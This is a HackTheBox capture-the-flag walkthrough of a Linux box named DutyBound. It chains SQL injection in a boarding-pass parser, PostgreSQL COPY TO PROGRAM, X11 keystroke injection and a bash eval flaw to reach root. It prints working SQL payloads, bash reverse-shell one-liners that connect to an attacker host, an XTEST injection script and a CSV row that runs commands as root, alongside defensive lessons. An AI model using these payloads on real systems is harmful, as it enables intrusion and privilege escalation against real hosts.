# DutyBound — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20SQLi%20%7C%20RCE%20%7C%20X11%20%7C%20LPE-red)

---

## Overview

DutyBound is a Linux box built around a self-service duty-free kiosk called **AirSnacks**. The exploit path chains five distinct weaknesses:

```
BCBP parser → SQL injection in the "airline individual use" field
  └─► PostgreSQL role has pg_execute_server_program → COPY ... TO PROGRAM → shell as postgres
        └─► world-writable X11 display :0 → XTEST keystroke injection → shell as dutyfree-kiosk
              └─► group-writable duty-rates.csv consumed by root systemd .path unit
                    └─► unsafe eval → root
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="airsnacks.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # postgres reverse shell port
export LPORT2="5555"                  # kiosk reverse shell port
```

---

## 1. Recon

```bash
nmap -Pn -n -p- --min-rate 1000 -T4 "$TARGET_IP"
```

Open ports:

```text
22/tcp  open  ssh
80/tcp  open  http   → redirects to HTTPS
443/tcp open  https  nginx — AirSnacks self-checkout
```

Add the vhost:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

The application exposes `/browse`, `/cart`, `/checkout/boarding-pass`, `/exit`, and `/health`.

---

## 2. Finding the Boarding-Pass Endpoint

The endpoint is not in the HTML — it is in the frontend JavaScript:

```bash
curl -sk "https://$HOST/static/app.js" | grep verify
```

```javascript
postJSON("/checkout/boarding-pass/verify", { raw: "" });
```

The scanner requires an active cart session. Add an item first:

```bash
JAR=/tmp/dutybound-cookies.txt
curl -sk -c "$JAR" -b "$JAR" \
  -H 'Content-Type: application/json' \
  -d '{"sku":"SNK-CRN"}' \
  "https://$HOST/cart/add"
```

---

## 3. Reverse-Engineering the BCBP Format

An empty `raw` value returns:

```json
{"error":"BCBP_ERR_FORMAT_CODE"}
```

BCBP (Bar Coded Boarding Pass) is a fixed-position IATA format: format code, passenger name, record locator, airport/carrier codes, flight number, date, class, seat, sequence number, and a conditional section carrying extra fields.

The parser returns a precise error per failed check:

| Test | Error | Meaning |
|------|-------|---------|
| Empty input | `BCBP_ERR_FORMAT_CODE` | Must start with `M` |
| Bad seat | `BCBP_ERR_SEAT_FORMAT` | Seat must look like `012A` |
| Bad sequence | `BCBP_ERR_SEQUENCE_FORMAT` | Sequence must look like `0001A` |
| Missing conditional | `BCBP_ERR_CONDITIONAL_REQUIRED` | A `>` conditional block is mandatory |
| Wrong item 10 length | `BCBP_ERR_ITEM10_MISMATCH` | 2-char hex length byte must match real data length |
| Wrong item 17 length | `BCBP_ERR_ITEM17_MISMATCH` | Same, for the per-leg sub-section |
| Session missing | `409 CART_EMPTY` | Add a cart item first |
| Issuer ≠ carrier | `BCBP_ERR_ISSUER_NOT_INTERLINE` | Last three bytes of the unique block must equal the carrier |

A working baseline looks like:

```json
{"raw":"M1DOE/JOHN EABCDEF LHRJFKHTB1234 032Y012A0001A121>6180WW6252BHTB000000000000003057"}
```

A successful response returns `200` with `audit_ref`, `dest`, and an `eligibility_token`.

> The injectable **"for individual airline use"** field trails the structured conditional block and is counted only in the top-level field size. Appending a single quote there and recalculating the hex length is the entry point.

---

## 4. SQL Injection in `airline_use`

A single quote in `airline_use` leaks the surrounding statement:

```json
{"detail":"unterminated quoted string at or near \"''')\"\nLINE 1: .../JOHN', 'HTB', '1234', '032', 'LHR', 'JFK', '', '', 94, ''')\n","error":"DCS_ERR_INTERNAL"}
```

The backend builds the `INSERT` with raw string interpolation — `... %d, '%s')" % (len(raw), bp.airline_use)` — not parameter binding.

A bare `'` lands inside a still-open parenthesis, so the payload must close it before stacking a new statement:

```sql
');SELECT pg_sleep(5);--
```

A `5.3s` response confirms stacked execution as role **`airsnacks_app`**.

### 4.1 — Confirm the Role

Do not assume RCE — prove it first with a divide-by-zero that only triggers if the membership holds:

```sql
');SELECT CASE WHEN pg_has_role(current_user,'pg_execute_server_program','member') THEN 1/0 ELSE NULL END;--
```

The error confirms membership in **`pg_execute_server_program`**, the predefined PostgreSQL role that allows `COPY ... TO/FROM PROGRAM`.

---

## 5. From SQLi to a Shell as `postgres`

`COPY ... TO PROGRAM` is a standalone statement, not an expression, so it cannot be nested inside the vulnerable `INSERT`. Since PostgreSQL's simple query protocol allows stacked statements separated by `;`, the payload closes the original `INSERT`, opens a new statement, and comments out the trailing quote:

```sql
');COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"';--
```

Listener on the attacker host:

```bash
nc -nvlp "$LPORT"
```

> `COPY ... TO PROGRAM` blocks the SQL statement — and therefore the HTTP request — for as long as the spawned shell lives. The `curl` call "times out"; this is expected. The reverse shell has already connected.

```text
postgres@dutyfree-kiosk7:~$ id
uid=114(postgres) gid=121(postgres) groups=121(postgres),120(ssl-cert)
```

---

## 6. Lateral Movement — X11 / XTEST

`postgres` is a dead-end account and cannot read the kiosk user's home directory. Process enumeration tells a different story:

```bash
ps aux | grep -i x
```

```text
dutyfree tty7  xinit /home/dutyfree-kiosk/.xinitrc -- /usr/bin/X :0 vt7 -nolisten tcp ...
```

An active **Openbox** desktop on display **`:0`**, with Firefox pinned in kiosk mode.

### 6.1 — The Actual Bug

```bash
ls -la /tmp/.X11-unix/
```

The X11 socket is **world-writable with no Xauthority**. Any local user can connect to `:0` and synthesize input. On X11, any client that can open the display socket is treated as a fully trusted client on that session.

### 6.2 — Synthetic Keystrokes

`xdotool` is not installed, so the path is **`python3-xlib` + the XTEST extension**. Openbox's `rc.xml` binds `Ctrl+Alt+T` to launch an `xterm` — which opens as the session's owner, **`dutyfree-kiosk`** — and then a command is typed into it one synthesized keystroke at a time.

```python
# xinject.py — minimal sketch
import time
from Xlib import X, XK, display
from Xlib.ext import xtest

d = display.Display(':0')  # no Xauthority needed

def key(name):
    ks = XK.string_to_keysym(name)
    if ks == 0:
        ks = ord(name)
    return d.keysym_to_keycode(ks)

# Ctrl+Alt+T → Openbox spawns xterm as dutyfree-kiosk
for name in ("Control_L", "Alt_L", "t"):
    xtest.fake_input(d, X.KeyPress, key(name))
for name in ("t", "Alt_L", "Control_L"):
    xtest.fake_input(d, X.KeyRelease, key(name))
d.sync()

time.sleep(2)
# ... type the reverse shell command, including Shift for : | > & ...
```

> The typing helper needs a complete character → keysym map. The first run dropped every `/`, `:` and `|` because no keysym was mapped (some requiring Shift), producing a silently malformed command. Map the specials — including the shifted ones — and verify the typed command actually ran before trusting the result.

Set `DISPLAY=:0` and run the injector:

```bash
DISPLAY=:0 python3 xinject.py 'bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT2> 0>&1"'
```

Listener:

```bash
nc -nvlp "$LPORT2"
```

```text
dutyfree-kiosk@dutyfree-kiosk7:~$ id
uid=1000(dutyfree-kiosk) gid=1000(dutyfree-kiosk) groups=1000(dutyfree-kiosk),1001(pos-ops)
```

**User flag:**

```bash
cat /home/dutyfree-kiosk/user.txt
```

```text
<USER_FLAG>
```

---

## 7. Privilege Escalation — Group-Writable CSV + Unsafe `eval`

`dutyfree-kiosk` is a member of **`pos-ops`**. Hunt for files that group can write:

```bash
find / -perm -g=w -type f 2>/dev/null | xargs ls -la 2>/dev/null | grep pos-ops
```

```text
-rw-rw-r-- 1 root pos-ops 97 Aug 26 14:21 /opt/vrs/data/duty-rates.csv
```

A root-owned, group-writable file is interesting on its own — but the real question is **who reads it, and with what privileges**:

```bash
systemctl cat vrs-duty-apply.path
systemctl cat vrs-duty-apply.service
cat /opt/vrs/bin/apply-duty-rates.sh
```

The relevant lines:

```bash
#!/bin/bash
set -euo pipefail
RATES="/opt/vrs/data/duty-rates.csv"
[ -s "$RATES" ] || exit 0

while IFS=, read -r tax_class duty_pct vat_pct; do
  (( ++lineno ))
  if [[ -z "$tax_class" || -z "$duty_pct" || -z "$vat_pct" ]]; then
    echo "apply-duty-rates: line $lineno: missing field" >&2; exit 1
  fi
  if ! [[ "$duty_pct" =~ ^[0-9]+$ && "$vat_pct" =~ ^[0-9]+$ ]]; then
    echo "apply-duty-rates: line $lineno: rate must be numeric" >&2; exit 1
  fi
  eval "${tax_class}=${duty_pct}"     # tax_class is NOT validated
done < "$RATES"

for req in SPIRITS WINE BEER SNACKS CONFECTIONERY; do
  if [[ -z "${!req:-}" ]]; then
    echo "apply-duty-rates: required category ${req} not in file" >&2; exit 1
  fi
done
```

Only `duty_pct` and `vat_pct` are checked numeric — **`tax_class` is injected into `eval`**.

### 7.1 — The `set -e` Trap

The script runs under `set -e`, so the payload must start with a command that succeeds — otherwise it aborts before your command runs. End the injected field with a harmless assignment so `=${duty_pct}` has somewhere to land. Keep the file's required rows so the post-loop category check still passes.

```bash
# backup the original
cp /opt/vrs/data/duty-rates.csv /tmp/duty-rates.csv.bak

# append a row: tax_class = "cat /root/root.txt > /tmp/rt;b", duty=45, vat=20
# eval becomes: cat … ; b=45   → command runs, then a valid assignment (no set -e abort)
```

A working row:

```text
cat /root/root.txt > /tmp/rt 2>&1;chmod 644 /tmp/rt;b,45,20
```

Trigger the `.path` unit by modifying the file:

```bash
cp /tmp/poc.csv /opt/vrs/data/duty-rates.csv
```

Then read the result:

```bash
cat /tmp/rt
```

```text
<ROOT_FLAG>
```

---

## 8. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 9. Lessons Learned

- **Format validation is not sanitization.** The BCBP parser checked every mandatory field, but the trailing "airline individual use" field was interpolated raw into SQL. Passing validation only proves the payload reached the vulnerable code path.
- **Over-privileged database roles turn SQLi into OS command execution.** `pg_execute_server_program` is meant for maintenance — when the web app role has it, a simple `INSERT` injection becomes `COPY ... TO PROGRAM`.
- **Prove the privilege, don't assume it.** The `pg_has_role` + divide-by-zero check turned a blind "maybe RCE" into a confirmed yes/no before committing to a reverse shell.
- **A world-writable X11 socket is full session hijack.** No Xauthority, no auth — any local user can inject keystrokes into another user's desktop. Local-only is not a security boundary.
- **`eval` on attacker-influenced data is command injection.** The script validated the numeric fields but trusted `tax_class`. Combined with a group-writable file watched by a root systemd unit, the path from `pos-ops` to root is trivial.
- **`set -e` changes payload design.** A failing command aborts the script silently — ending the injected field with a valid assignment lets the eval complete without aborting.
